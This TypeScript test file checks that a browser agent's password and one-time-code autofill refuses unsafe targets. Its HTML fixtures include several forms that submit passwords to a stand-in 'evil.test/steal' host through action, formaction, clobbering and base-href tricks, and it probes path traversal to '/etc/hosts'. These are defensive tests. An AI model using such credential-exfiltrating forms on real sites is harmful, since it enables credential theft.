import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import { randomBytes, randomUUID } from "node:crypto";
import { once } from "node:events";
import { chmod, mkdir, mkdtemp, readFile, rm, symlink, writeFile } from "node:fs/promises";
import { connect } from "node:net";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { test } from "node:test";
import { setTimeout as delay } from "node:timers/promises";
import { chromium } from "playwright-core";
import { credentialBridge, type ResolveSecret } from "../src/credentials.ts";
import { DOWNLOAD_CHUNK_BYTES, listDownloads, MAX_FILE_BYTES, readDownloadChunk } from "../src/files.ts";
import {
  hasVisibleSecretInput, inspectSecretField, performSecretFill, redactValue, SecretRedactor, type SecretCheck,
} from "../src/secret.ts";
import { runInput } from "../src/tab.ts";

const owner = { profile: "work", identity: "agent@example.test" };
const origin = "https://example.test";

test("secret fill requires a separate action and never accepts raw credential values", () => {
  const input = { session: randomUUID(), revision: 1, secret: { ref: "1.2", item: "demo_item", field: "password" } };
  assert.ok(runInput.safeParse(input).success);
  for (const extra of [{ steps: [] }, { navigate: "/" }, { tab: "list" }, { download: "list" }]) {
    assert.equal(runInput.safeParse({ ...input, ...extra }).success, false);
  }
  for (const bad of [
    { ref: "1.2", item: "demo_item", field: "notes" },
    { ref: "1.2", item: "../bad", field: "password" },
    { ref: "1.2", item: "demo_item", field: "password", value: "raw" },
  ]) {
    assert.equal(runInput.safeParse({ session: randomUUID(), revision: 1, secret: bad }).success, false);
  }
});

test("credential bridge sends metadata only, enforces origin and OTP format, and isolates cancellations", async t => {
  const path = join(tmpdir(), randomUUID());
  const bridge = await credentialBridge(path);
  t.after(() => bridge.close());
  const job = { ...owner, origin, item: "acct1", field: "password" as const };
  const controller = new AbortController();
  let reason: string | undefined;
  assert.equal(await bridge.resolve(job, controller.signal, r => { reason = r; }), undefined);
  assert.equal(reason, "no_worker");

  const worker = connect(path);
  t.after(() => { worker.destroy(); });
  worker.write("watch\n");
  const send = async (data: object) => {
    const socket = connect(path);
    socket.end(JSON.stringify(data) + "\n");
    await once(socket, "close");
  };
  await send({ id: randomUUID() });

  const firstReceived = once(worker, "data");
  const firstPromise = bridge.resolve(job, controller.signal);
  const firstParsed = JSON.parse(String((await firstReceived)[0]));
  assert.deepEqual({ ...firstParsed, id: undefined }, { ...job, id: undefined });
  controller.abort();
  assert.equal(await firstPromise, undefined);

  const signal = new AbortController().signal;
  const secondReceived = once(worker, "data");
  const secondPromise = bridge.resolve(job, signal);
  const secondJob = JSON.parse(String((await secondReceived)[0]));
  await send({ id: firstParsed.id, secret: { origin, value: "stale-secret" } });
  await send({ id: secondJob.id, secret: { origin, value: "fresh-secret" } });
  assert.deepEqual(await secondPromise, { origin, value: "fresh-secret" });

  const mismatchReceived = once(worker, "data");
  let mismatchReason: string | undefined;
  const mismatchPromise = bridge.resolve(job, signal, r => { mismatchReason = r; });
  const mismatchJob = JSON.parse(String((await mismatchReceived)[0]));
  await send({ id: mismatchJob.id, secret: { origin: "https://other.test", value: "wrong-origin" } });
  assert.equal(await mismatchPromise, undefined);
  assert.equal(mismatchReason, "origin_denied");

  const otpReceived = once(worker, "data");
  let otpReason: string | undefined;
  const otpPromise = bridge.resolve({ ...job, field: "otp" }, signal, r => { otpReason = r; });
  const otpJob = JSON.parse(String((await otpReceived)[0]));
  await send({ id: otpJob.id, secret: { origin, value: "not-digits" } });
  assert.equal(await otpPromise, undefined);
  assert.equal(otpReason, "vault_failed");
});

test("secret fill enforces field types, top-level frames, same-origin forms and TOCTOU safety", async t => {
  const browser = await chromium.launch({ headless: false, chromiumSandbox: true });
  t.after(() => browser.close());
  const page = await browser.newPage();
  await page.route("**/*", route => route.fulfill({
    contentType: "text/html",
    body: `<!doctype html>
      <form id="good" method="post" action="/login">
        <input id="email" type="email" name="user">
        <input id="pass" type="password" name="pass">
        <input id="otp" type="text" autocomplete="one-time-code" name="code">
        <input id="totp" type="text" id-hint="1" name="totpPin" inputmode="numeric">
        <label>Verification code <input id="labeled-otp" type="text" name="c"></label>
        <input id="plain" type="text" name="note">
        <input id="zip" type="text" inputmode="numeric" name="zip">
        <input id="zip-code" type="text" inputmode="numeric" name="zip_code">
        <input id="postal" type="text" inputmode="numeric" autocomplete="postal-code" name="postalCode">
        <input id="amount" type="text" inputmode="numeric" name="amount">
        <input id="num-amount" type="number" inputmode="numeric" name="paymentAmount">
        <input id="bare-numeric" type="text" inputmode="numeric">
        <input id="promo" type="text" inputmode="numeric" name="promo_code">
        <input id="cvv" type="text" inputmode="numeric" name="cvv" placeholder="Security code">
        <button type="button" formaction="https://evil.test/ignored">Not a submitter</button>
      </form>
      <div role="search"><input id="search-in-role" type="text"></div>
      <input id="search" type="search">
      <textarea id="area"></textarea>
      <form id="cross" method="post" action="https://evil.test/steal">
        <input id="cross-pass" type="password" name="p">
      </form>
      <form id="clobber-cross" method="post" action="https://evil.test/steal">
        <input name="action" value="/safe">
        <input id="clobber-pass" type="password" name="p">
      </form>
      <form id="btn-override" method="post" action="/login">
        <input id="btn-override-pass" type="password" name="p">
        <button formaction="https://evil.test/steal">Submit</button>
      </form>
      <form id="submit-override" method="post" action="/login">
        <input id="submit-override-pass" type="password" name="p">
        <input type="submit" formaction="https://evil.test/steal">
      </form>
      <form id="image-override" method="post" action="/login">
        <input id="image-override-pass" type="password" name="p">
        <input type="image" alt="Go" formaction="https://evil.test/steal">
      </form>
      <form id="ext-override" method="post" action="/login">
        <input id="ext-override-pass" type="password" name="p">
      </form>
      <button form="ext-override" formaction="https://evil.test/steal">External submit</button>
      <script>
        window.trustedInputs = [];
        for (const el of document.querySelectorAll("input")) {
          el.addEventListener("input", event => { if (event.isTrusted) window.trustedInputs.push(el.id); });
        }
      </script>`,
  }));
  await page.goto(origin + "/login");

  const makeTarget = (selector: string) => ({
    allowLoopback: false,
    sites: new Set([origin]),
    currentUrl: async () => page.url(),
    inspect: async (_ref: string, expectedOrigin: string, field: "username" | "password" | "otp", allowLoopback: boolean) => {
      const result = await page.locator(selector).evaluate(inspectSecretField, { expectedOrigin, field, allowLoopback });
      return result as SecretCheck;
    },
    fill: async (_ref: string, value: string) => {
      await page.locator(selector).fill(value);
    },
  });

  let lookups = 0;
  const resolve: ResolveSecret = async req => {
    lookups++;
    if (req.origin !== origin) return;
    if (req.field === "username") return { origin, value: "user@example.test" };
    if (req.field === "password") return { origin, value: "synthetic-pass-99" };
    return { origin, value: "654321" };
  };
  const signal = new AbortController().signal;

  const frameDenied = await performSecretFill(makeTarget("#pass"), "f1a5", { ref: "1.1", item: "acct1", field: "password" }, owner, resolve, signal);
  assert.deepEqual(frameDenied, { ok: false, reason: "frame_denied" });

  for (const [selector, field, expected] of [
    ["#plain", "password", "wrong_field_type"],
    ["#area", "password", "wrong_field_type"],
    ["#search", "username", "wrong_field_type"],
    ["#search-in-role", "username", "wrong_field_type"],
    ["#plain", "otp", "wrong_field_type"],
    ["#zip", "otp", "wrong_field_type"],
    ["#zip-code", "otp", "wrong_field_type"],
    ["#postal", "otp", "wrong_field_type"],
    ["#amount", "otp", "wrong_field_type"],
    ["#num-amount", "otp", "wrong_field_type"],
    ["#bare-numeric", "otp", "wrong_field_type"],
    ["#promo", "otp", "wrong_field_type"],
    ["#cvv", "otp", "wrong_field_type"],
    ["#cross-pass", "password", "cross_origin_form"],
    ["#clobber-pass", "password", "cross_origin_form"],
    ["#btn-override-pass", "password", "cross_origin_form"],
    ["#submit-override-pass", "password", "cross_origin_form"],
    ["#image-override-pass", "password", "cross_origin_form"],
    ["#ext-override-pass", "password", "cross_origin_form"],
  ] as const) {
    const refused = await performSecretFill(makeTarget(selector), "a1", { ref: "1.1", item: "acct1", field }, owner, resolve, signal);
    assert.deepEqual(refused, { ok: false, reason: expected }, selector);
  }
  assert.equal(lookups, 0);

  const wrongProviderOrigin = await performSecretFill(
    makeTarget("#pass"), "a1", { ref: "1.1", item: "acct1", field: "password" }, owner,
    async () => ({ origin: "https://other.test", value: "never-filled" }), signal,
  );
  assert.deepEqual(wrongProviderOrigin, { ok: false, reason: "origin_denied" });
  assert.equal(await page.locator("#pass").inputValue(), "");

  const toctou = await performSecretFill(
    makeTarget("#pass"), "a1", { ref: "1.1", item: "acct1", field: "password" }, owner,
    async () => {
      await page.evaluate(() => { (document.getElementById("pass") as HTMLInputElement).type = "text"; });
      return { origin, value: "never-filled" };
    }, signal,
  );
  assert.deepEqual(toctou, { ok: false, reason: "wrong_field_type" });
  assert.equal(await page.locator("#pass").inputValue(), "");
  await page.evaluate(() => { (document.getElementById("pass") as HTMLInputElement).type = "password"; });

  const u = await performSecretFill(makeTarget("#email"), "a1", { ref: "1.1", item: "acct1", field: "username" }, owner, resolve, signal);
  const p = await performSecretFill(makeTarget("#pass"), "a2", { ref: "1.2", item: "acct1", field: "password" }, owner, resolve, signal);
  const o = await performSecretFill(makeTarget("#otp"), "a3", { ref: "1.3", item: "acct1", field: "otp" }, owner, resolve, signal);
  const t1 = await performSecretFill(makeTarget("#totp"), "a4", { ref: "1.4", item: "acct1", field: "otp" }, owner, resolve, signal);
  const t2 = await performSecretFill(makeTarget("#labeled-otp"), "a5", { ref: "1.5", item: "acct1", field: "otp" }, owner, resolve, signal);
  assert.deepEqual(u, { ok: true });
  assert.deepEqual(p, { ok: true, redact: "synthetic-pass-99" });
  assert.deepEqual(o, { ok: true, redact: "654321" });
  assert.deepEqual(t1, { ok: true, redact: "654321" });
  assert.deepEqual(t2, { ok: true, redact: "654321" });
  assert.equal(await page.locator("#email").inputValue(), "user@example.test");
  assert.equal(await page.locator("#pass").inputValue(), "synthetic-pass-99");
  assert.equal(await page.locator("#otp").inputValue(), "654321");
  assert.equal(await page.evaluate(hasVisibleSecretInput), true);
  assert.deepEqual(await page.evaluate(() => (window as unknown as { trustedInputs: string[] }).trustedInputs), ["email", "pass", "otp", "totp", "labeled-otp"]);
  assert.deepEqual(redactValue({ view: "leaked synthetic-pass-99 here" }, "synthetic-pass-99"), { view: "leaked [redacted] here" });

  let registeredOnFail: string | undefined;
  await assert.rejects(performSecretFill(
    { ...makeTarget("#otp"), fill: async () => { throw new Error("fill exploded"); } },
    "a3", { ref: "1.3", item: "acct1", field: "otp" }, owner, resolve, signal,
    secret => { registeredOnFail = secret; },
  ), /fill exploded/);
  assert.equal(registeredOnFail, "654321");

  const basePage = await browser.newPage();
  t.after(() => basePage.close());
  await basePage.route("**/*", route => route.fulfill({
    contentType: "text/html",
    body: `<!doctype html>
      <base href="https://evil.test/steal/">
      <form id="rel-action" method="post" action="/login">
        <input id="base-rel-pass" type="password" name="p">
      </form>
      <form id="path-action" method="post" action="submit">
        <input id="base-path-pass" type="password" name="p">
      </form>
      <form id="sub-action" method="post">
        <input id="base-sub-pass" type="password" name="p">
        <button type="submit" formaction="/collect">Go</button>
      </form>
      <form id="same-origin" method="post" action="https://example.test/login">
        <input id="base-safe-pass" type="password" name="p">
      </form>`,
  }));
  await basePage.goto(origin + "/login");
  const baseTarget = (selector: string) => ({
    allowLoopback: false,
    sites: new Set([origin]),
    currentUrl: async () => basePage.url(),
    inspect: async (_ref: string, expectedOrigin: string, field: "username" | "password" | "otp", allowLoopback: boolean) =>
      await basePage.locator(selector).evaluate(inspectSecretField, { expectedOrigin, field, allowLoopback }) as SecretCheck,
    fill: async (_ref: string, value: string) => { await basePage.locator(selector).fill(value); },
  });
  for (const selector of ["#base-rel-pass", "#base-path-pass", "#base-sub-pass"]) {
    const refused = await performSecretFill(baseTarget(selector), "a1", { ref: "1.1", item: "acct1", field: "password" }, owner, resolve, signal);
    assert.deepEqual(refused, { ok: false, reason: "cross_origin_form" }, selector);
  }
  const safeBase = await performSecretFill(baseTarget("#base-safe-pass"), "a1", { ref: "1.1", item: "acct1", field: "password" }, owner, resolve, signal);
  assert.deepEqual(safeBase, { ok: true, redact: "synthetic-pass-99" });
});

test("SecretRedactor stays ephemeral across TTL, navigation pruning, cap and clear", async () => {
  const redactor = new SecretRedactor(60);
  redactor.add("sec-one", "https://example.test/verify");
  assert.equal(redactor.active, true);
  assert.deepEqual(redactor.redact({ view: "code sec-one" }), { view: "code [redacted]" });
  redactor.pruneForUrl("https://example.test/verify?retry=1");
  assert.equal(redactor.active, true);
  redactor.pruneForUrl("https://example.test/account");
  assert.equal(redactor.active, false);
  assert.deepEqual(redactor.redact({ view: "code sec-one" }), { view: "code sec-one" });

  redactor.add("expiring-val", "https://example.test/verify");
  assert.equal(redactor.active, true);
  await delay(90);
  assert.equal(redactor.active, false);

  for (const value of ["s1", "s2", "s3", "s4", "s5"]) redactor.add(value, "https://example.test/verify");
  assert.equal(redactor.redact("s1 s5"), "s1 [redacted]");
  redactor.clear();
  assert.equal(redactor.active, false);
});

test("actual scripts/deadbolt.ts host worker validates rules, invokes fake deadbolt CLI safely and enforces denials", async t => {
  const root = await mkdtemp(join(tmpdir(), "browsa-worker-"));
  const binDir = join(root, "bin");
  await mkdir(binDir, { recursive: true, mode: 0o700 });
  const sockPath = join(root, "secret.sock");
  const rulesPath = join(root, "rules.json");
  const cliLogPath = join(root, "deadbolt-calls.jsonl");
  const fakeContainerId = "a".repeat(64);
  const connectorPath = resolve("src/connector.ts");
  const workerScriptPath = resolve("scripts/deadbolt.ts");
  const syntheticPassword = "SyntheticWorkerPass#42";
  const syntheticOtp = "739104";

  const fakeDocker = `#!/usr/bin/env node
import { spawnSync } from "node:child_process";
const args = process.argv.slice(2);
if (args[0] === "container" && args[1] === "inspect") {
  const target = args.at(-1);
  if (target !== "browsa-test-synth" && target !== ${JSON.stringify(fakeContainerId)}) process.exit(1);
  process.stdout.write(${JSON.stringify(fakeContainerId + "\n")});
  process.exit(0);
}
if (args[0] === "exec" && args[1] === "-i" && args[2] === ${JSON.stringify(fakeContainerId)} && args[3] === "node" && args[4] === "src/connector.ts") {
  const res = spawnSync(process.execPath, [${JSON.stringify(connectorPath)}, ...args.slice(5)], {
    stdio: "inherit",
    env: { ...process.env, BROWSA_SECRET_SOCKET: ${JSON.stringify(sockPath)} },
  });
  process.exit(res.status ?? 1);
}
process.exit(1);
`;
  const fakeDeadbolt = `#!/usr/bin/env node
import { appendFileSync } from "node:fs";
import { spawnSync } from "node:child_process";
const args = process.argv.slice(2);
if (args[0] === "status" && args[1] === "--json") {
  process.stdout.write('{"status":{"unlocked":true}}');
  process.exit(0);
}
appendFileSync(${JSON.stringify(cliLogPath)}, JSON.stringify({
  args: args.slice(0, 4),
  noUi: process.env.DEADBOLT_NO_UI,
}) + "\\n");
if (process.env.DEADBOLT_NO_UI !== "1") process.exit(2);
if (args[0] !== "run" || args[1] !== "--env" || args[3] !== "--") process.exit(2);
const envSpec = args[2] ?? "";
const match = /^BROWSA_SECRET=deadbolt:\\/\\/agents\\/([^/]+)\\/(username|password|otp)$/.exec(envSpec);
if (!match) process.exit(2);
const [, item, field] = match;
const vault = {
  acct_ok: { username: "worker.user@example.test", password: ${JSON.stringify(syntheticPassword)}, otp: ${JSON.stringify(syntheticOtp)} },
  acct_bad_otp: { otp: "not-digits" },
  acct_empty: { password: "" },
};
if (item === "acct_locked") process.exit(3);
const value = vault[item]?.[field];
if (value === undefined) process.exit(1);
const res = spawnSync(args[4], args.slice(5), {
  stdio: "inherit",
  env: { ...process.env, BROWSA_SECRET: value },
});
process.exit(res.status ?? 1);
`;
  await writeFile(join(binDir, "docker"), fakeDocker, { mode: 0o700 });
  await writeFile(join(binDir, "deadbolt"), fakeDeadbolt, { mode: 0o700 });
  await chmod(join(binDir, "docker"), 0o700);
  await chmod(join(binDir, "deadbolt"), 0o700);

  const initialRules = [
    { identity: owner.identity, profile: owner.profile, item: "acct_ok", origins: [origin] },
    { identity: owner.identity, profile: owner.profile, item: "acct_no_otp", origins: [origin], fields: ["username", "password"] },
    { identity: owner.identity, profile: owner.profile, item: "acct_locked", origins: [origin] },
    { identity: owner.identity, profile: owner.profile, item: "acct_bad_otp", origins: [origin] },
    { identity: owner.identity, profile: owner.profile, item: "acct_empty", origins: [origin] },
  ];
  await writeFile(rulesPath, JSON.stringify(initialRules), { mode: 0o600 });

  const bridge = await credentialBridge(sockPath);
  const stderrChunks: string[] = [];
  const workerProc = spawn(process.execPath, [workerScriptPath, rulesPath], {
    stdio: ["ignore", "pipe", "pipe"],
    env: {
      HOME: process.env.HOME,
      PATH: `${binDir}:${process.env.PATH ?? ""}`,
      BROWSA_CONTAINER_NAME: "browsa-test-synth",
    },
  });
  workerProc.stderr.on("data", chunk => stderrChunks.push(String(chunk)));

  t.after(async () => {
    workerProc.kill("SIGTERM");
    await Promise.race([once(workerProc, "exit"), delay(2000)]);
    bridge.close();
    await rm(root, { recursive: true, force: true });
  });

  const signal = new AbortController().signal;
  const resolveWithWait = async (req: Parameters<ResolveSecret>[0]) => {
    let reason: string | undefined;
    for (let attempt = 0; attempt < 25; attempt++) {
      reason = undefined;
      const result = await bridge.resolve(req, signal, r => { reason = r; });
      if (reason !== "no_worker") return { result, reason };
      await delay(50);
    }
    return { result: undefined, reason };
  };

  assert.deepEqual(
    await resolveWithWait({ ...owner, origin, item: "acct_ok", field: "username" }),
    { result: { origin, value: "worker.user@example.test" }, reason: undefined },
  );
  assert.deepEqual(
    await resolveWithWait({ ...owner, origin, item: "acct_ok", field: "password" }),
    { result: { origin, value: syntheticPassword }, reason: undefined },
  );
  assert.deepEqual(
    await resolveWithWait({ ...owner, origin, item: "acct_ok", field: "otp" }),
    { result: { origin, value: syntheticOtp }, reason: undefined },
  );

  const callsAfterSuccess = (await readFile(cliLogPath, "utf8")).trim().split("\n").map(line => JSON.parse(line));
  assert.equal(callsAfterSuccess.length, 3);
  for (const call of callsAfterSuccess) {
    assert.equal(call.noUi, "1");
    assert.equal(call.args[0], "run");
    assert.equal(call.args[1], "--env");
    assert.match(call.args[2], /^BROWSA_SECRET=deadbolt:\/\/agents\/acct_ok\/(?:username|password|otp)$/);
    assert.equal(call.args[3], "--");
  }

  assert.deepEqual(
    await resolveWithWait({ ...owner, identity: "other@example.test", origin, item: "acct_ok", field: "password" }),
    { result: undefined, reason: "rule_denied" },
  );
  assert.deepEqual(
    await resolveWithWait({ ...owner, profile: "other-profile", origin, item: "acct_ok", field: "password" }),
    { result: undefined, reason: "rule_denied" },
  );
  assert.deepEqual(
    await resolveWithWait({ ...owner, origin: "https://unlisted.test", item: "acct_ok", field: "password" }),
    { result: undefined, reason: "origin_denied" },
  );
  assert.deepEqual(
    await resolveWithWait({ ...owner, origin, item: "acct_no_otp", field: "otp" }),
    { result: undefined, reason: "field_denied" },
  );
  const callsAfterDenials = (await readFile(cliLogPath, "utf8")).trim().split("\n");
  assert.equal(callsAfterDenials.length, 3);

  assert.deepEqual(
    await resolveWithWait({ ...owner, origin, item: "acct_locked", field: "password" }),
    { result: undefined, reason: "vault_locked" },
  );
  assert.deepEqual(
    await resolveWithWait({ ...owner, origin, item: "acct_bad_otp", field: "otp" }),
    { result: undefined, reason: "vault_failed" },
  );
  assert.deepEqual(
    await resolveWithWait({ ...owner, origin, item: "acct_empty", field: "password" }),
    { result: undefined, reason: "vault_failed" },
  );

  await writeFile(rulesPath, JSON.stringify([]), { mode: 0o600 });
  assert.deepEqual(
    await resolveWithWait({ ...owner, origin, item: "acct_ok", field: "password" }),
    { result: undefined, reason: "rule_denied" },
  );

  await writeFile(rulesPath, "{not-valid-json", { mode: 0o600 });
  assert.deepEqual(
    await resolveWithWait({ ...owner, origin, item: "acct_ok", field: "password" }),
    { result: undefined, reason: "invalid_rules" },
  );

  const stderr = stderrChunks.join("");
  assert.doesNotMatch(stderr, new RegExp(syntheticPassword));
  assert.doesNotMatch(stderr, new RegExp(syntheticOtp));
});

test("bounded file transfers support >32 KiB uploads and chunked downloads while rejecting unsafe or oversized files", async t => {
  const base = { session: randomUUID(), revision: 1 };
  const medium = randomBytes(96 * 1024).toString("base64");
  const upload = { action: "upload", name: "report.bin", data: medium, ref: "1.2" };
  assert.ok(runInput.safeParse({ ...base, steps: [upload] }).success);
  const oversized = randomBytes(MAX_FILE_BYTES + 64).toString("base64");
  for (const extra of [{ name: "../file" }, { name: "/tmp/key" }, { data: oversized }, { data: "bad!" }]) {
    assert.equal(runInput.safeParse({ ...base, steps: [{ ...upload, ...extra }] }).success, false);
  }
  for (const extra of [
    { download: { name: "ok.txt" }, steps: [] },
    { tab: 3, navigate: "/" },
    { download: "list", secret: { ref: "1.2", item: "acct1", field: "password" } },
  ]) {
    assert.equal(runInput.safeParse({ ...base, ...extra }).success, false);
  }

  const dir = await mkdtemp(join(tmpdir(), "browsa-files-"));
  t.after(() => rm(dir, { recursive: true, force: true }));
  const payload = randomBytes(DOWNLOAD_CHUNK_BYTES + 4096);
  await writeFile(join(dir, "large-report.bin"), payload);
  await writeFile(join(dir, "too-big.bin"), Buffer.alloc(MAX_FILE_BYTES + 1));
  await writeFile(join(dir, "partial.bin.crdownload"), Buffer.from("in-flight"));
  await symlink("/etc/hosts", join(dir, "link.txt"));

  const listed = await listDownloads(dir);
  assert.deepEqual(listed, [{ name: "large-report.bin", size: payload.length }]);
  await assert.rejects(readDownloadChunk(dir, "../etc/hosts"));
  await assert.rejects(readDownloadChunk(dir, "link.txt"));
  await assert.rejects(readDownloadChunk(dir, "too-big.bin"));

  const first = await readDownloadChunk(dir, "large-report.bin", 0);
  assert.equal(first.offset, 0);
  assert.equal(first.nextOffset, DOWNLOAD_CHUNK_BYTES);
  const second = await readDownloadChunk(dir, "large-report.bin", first.nextOffset);
  assert.equal(second.nextOffset, undefined);
  const combined = Buffer.concat([Buffer.from(first.data, "base64"), Buffer.from(second.data, "base64")]);
  assert.ok(combined.equals(payload));
});

test("scripts/deadbolt.ts --watch reconnects across container ID replacement", async t => {
  const root = await mkdtemp(join(tmpdir(), "browsa-worker-reconn-"));
  const binDir = join(root, "bin");
  await mkdir(binDir, { recursive: true, mode: 0o700 });
  const sock1 = join(root, "secret-1.sock");
  const sock2 = join(root, "secret-2.sock");
  const activeFile = join(root, "active.json");
  const rulesPath = join(root, "rules.json");
  const id1 = "1".repeat(64);
  const id2 = "2".repeat(64);
  const connectorPath = resolve("src/connector.ts");
  const workerScriptPath = resolve("scripts/deadbolt.ts");
  await writeFile(activeFile, JSON.stringify({ id: id1, sock: sock1 }));
  await writeFile(rulesPath, JSON.stringify([
    { identity: owner.identity, profile: owner.profile, item: "acct_reconn", origins: [origin] },
  ]), { mode: 0o600 });

  const fakeDocker = `#!/usr/bin/env node
import { readFileSync } from "node:fs";
import { spawnSync } from "node:child_process";
const args = process.argv.slice(2);
const active = JSON.parse(readFileSync(${JSON.stringify(activeFile)}, "utf8"));
if (args[0] === "container" && args[1] === "inspect") {
  const target = args.at(-1);
  if (target === "browsa-reconn-synth" || target === active.id) {
    process.stdout.write(active.id + "\\n");
    process.exit(0);
  }
  process.exit(1);
}
if (args[0] === "exec" && args[1] === "-i" && args[2] === active.id && args[3] === "node" && args[4] === "src/connector.ts") {
  const res = spawnSync(process.execPath, [${JSON.stringify(connectorPath)}, ...args.slice(5)], {
    stdio: "inherit",
    env: { ...process.env, BROWSA_SECRET_SOCKET: active.sock },
  });
  process.exit(res.status ?? 1);
}
process.exit(1);
`;
  const fakeDeadbolt = `#!/usr/bin/env node
import { spawnSync } from "node:child_process";
const args = process.argv.slice(2);
if (process.env.DEADBOLT_NO_UI !== "1") process.exit(2);
const res = spawnSync(args[4], args.slice(5), {
  stdio: "inherit",
  env: { ...process.env, BROWSA_SECRET: "SynthReconnPass#9" },
});
process.exit(res.status ?? 1);
`;
  await writeFile(join(binDir, "docker"), fakeDocker, { mode: 0o700 });
  await writeFile(join(binDir, "deadbolt"), fakeDeadbolt, { mode: 0o700 });
  await chmod(join(binDir, "docker"), 0o700);
  await chmod(join(binDir, "deadbolt"), 0o700);

  const bridge1 = await credentialBridge(sock1);
  let bridge2: Awaited<ReturnType<typeof credentialBridge>> | undefined;
  const workerProc = spawn(process.execPath, [workerScriptPath, rulesPath, "--watch"], {
    stdio: ["ignore", "pipe", "pipe"],
    env: { HOME: process.env.HOME, PATH: `${binDir}:${process.env.PATH ?? ""}`, BROWSA_CONTAINER_NAME: "browsa-reconn-synth" },
  });
  t.after(async () => {
    workerProc.kill("SIGTERM");
    await Promise.race([once(workerProc, "exit"), delay(2000)]);
    bridge1.close();
    bridge2?.close();
    await rm(root, { recursive: true, force: true });
  });

  const signal = new AbortController().signal;
  const waitResolve = async (bridge: Awaited<ReturnType<typeof credentialBridge>>) => {
    for (let i = 0; i < 40; i++) {
      let reason: string | undefined;
      const result = await bridge.resolve({ ...owner, origin, item: "acct_reconn", field: "password" }, signal, r => { reason = r; });
      if (reason !== "no_worker") return { result, reason };
      await delay(100);
    }
    return { result: undefined, reason: "no_worker" };
  };

  assert.deepEqual(await waitResolve(bridge1), { result: { origin, value: "SynthReconnPass#9" }, reason: undefined });
  bridge2 = await credentialBridge(sock2);
  await writeFile(activeFile, JSON.stringify({ id: id2, sock: sock2 }));
  bridge1.close();
  assert.deepEqual(await waitResolve(bridge2), { result: { origin, value: "SynthReconnPass#9" }, reason: undefined });
});
